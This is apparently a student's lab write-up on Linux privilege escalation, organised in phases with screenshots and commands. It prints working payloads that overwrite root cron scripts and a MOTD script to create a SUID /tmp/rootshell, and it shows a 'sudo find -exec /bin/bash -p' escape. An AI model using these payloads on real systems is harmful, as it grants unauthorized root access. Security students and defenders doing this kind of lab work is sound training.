PHASE 0: Preperations/Checks
<img width="1347" height="565" alt="image" src="https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9" />
This screenshot shows hostname, id, and sudo -l.


[LINK to the LinPEAS FULL OUTPUT](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt)

<img width="1185" height="872" alt="image" src="https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36" />
This screenshot shows find /-perm -4000 -type f 2>/dev/null

<img width="1281" height="885" alt="image" src="https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af" />
This screenshot shows 

find / -perm -4000 -type f 2>/dev/null
ls -ld /opt/lab/bin
ls -la /opt/lab/bin
ls -ld /opt/lab/scripts
ls -la /opt/lab/scripts
ls -ld /etc/update-motd.d
cat /etc/cron.d/lab-backup
cat /etc/cron.d/lab-rotate
cat /etc/cron.d/lab-agent
echo "$PATH"


<img width="1184" height="610" alt="image" src="https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527" />



cat /etc/profile.d/lab-path.sh
ls -l /opt/lab/bin/agent
ls -l /opt/lab/bin/python3
cat /opt/lab/bin/backup.sh
cat /opt/lab/scripts/rotate.sh
ls -la /opt/lab/tools

PHASE 1: Writeable directory and root cron

<img width="926" height="380" alt="image" src="https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9" />
cat /etc/cron.d/lab-backup
ls -ld /opt/lab/bin
cat /opt/lab/bin/backup.sh

REPLACE IT

cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V1] Backup cron payload executed"
EOF
chmod +x /opt/lab/bin/backup.sh
cat /opt/lab/bin/backup.sh


Before waiting 5 min:

<img width="1649" height="677" alt="image" src="https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7" />



echo '#!/bin/bash' > /opt/lab/bin/backup.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/bin/backup.sh



After 5+ minutes:

<img width="1596" height="828" alt="image" src="https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702" />

After running the commands, it shows uid=0(root) in the final line. 


PHASE 2: Sudo NOPASSWD wildcard (find)
<img width="1306" height="588" alt="image" src="https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b" />
This screenshot shows running sudo find /opt/lab/tools/ -exec /bin/bash -p \;
this brings to root where I ran hostname and id.

PHASE 3: World-writable cron script

Before waiting 5 min:

<img width="1590" height="590" alt="image" src="https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa" />
screenshot shows the echo '#!/bin/bash' > /opt/lab/scripts/rotate.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/scripts/rotate.sh
commands.


After waiting 5 min:

<img width="1601" height="779" alt="image" src="https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce" />


PHASE 4: Missing Agent/Binary
Before the Wait
<img width="1607" height="511" alt="image" src="https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645" />


After the wait:
<img width="1662" height="650" alt="image" src="https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612" />

PHASE 5: Path hijack
<img width="1252" height="780" alt="image" src="https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b" />

PHASE 6: World-writable MOTD directory
Before Disconnect:

<img width="1524" height="543" alt="image" src="https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b" />

cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V6] MOTD payload executed"
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
cat /etc/update-motd.d/99-lab-pwn

After Reconnect:
<img width="922" height="839" alt="image" src="https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30" />
This screenshot shows the scruipt executed

<img width="971" height="437" alt="image" src="https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd" />
This shows id and hostname


PHASE 7: SUID Python
<img width="1452" height="922" alt="image" src="https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7" />
Python One liner


